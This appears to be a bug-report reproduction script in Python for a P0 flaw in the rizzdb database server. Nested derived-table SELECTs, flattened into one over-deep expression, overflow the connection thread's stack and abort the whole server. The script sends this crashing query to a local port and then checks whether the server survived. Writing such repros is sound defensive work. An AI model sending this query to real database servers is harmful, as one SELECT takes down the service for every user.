# P0: release-server stack overflow (process abort) from one SELECT. Each derived table level is
# within Limit::TreeDepth (257), but derived-table flattening (rizzdb-query
# src/sql/subquery/flatten.rs `substitute`) composes the levels into one expression whose height is
# the sum of the levels' heights, with no re-check; later recursive walks overflow the connection
# thread's stack and the whole server aborts ("has overflowed its stack").
# Usage: python3 repro_flatten_stack.py [levels=6] [ops=200] [port=55430]
import sys, psycopg
lv=int(sys.argv[1]) if len(sys.argv)>1 else 6
ops=int(sys.argv[2]) if len(sys.argv)>2 else 200
port=sys.argv[3] if len(sys.argv)>3 else "55430"
s="(SELECT 1 AS x)"
for _ in range(lv): s="(SELECT x"+" + 1"*ops+f" AS x FROM {s} d)"
q="SELECT * FROM "+s+" z"
dsn=f"host=127.0.0.1 port={port} user=u password=p dbname=postgres"
try:
    with psycopg.connect(dsn, autocommit=True) as c: print(c.execute(q).fetchall())
except Exception as e: print("ERR", type(e).__name__, str(e)[:200])
try:
    psycopg.connect(dsn, connect_timeout=3).close(); print("server alive")
except Exception as e: print("SERVER DOWN:", str(e)[:100])
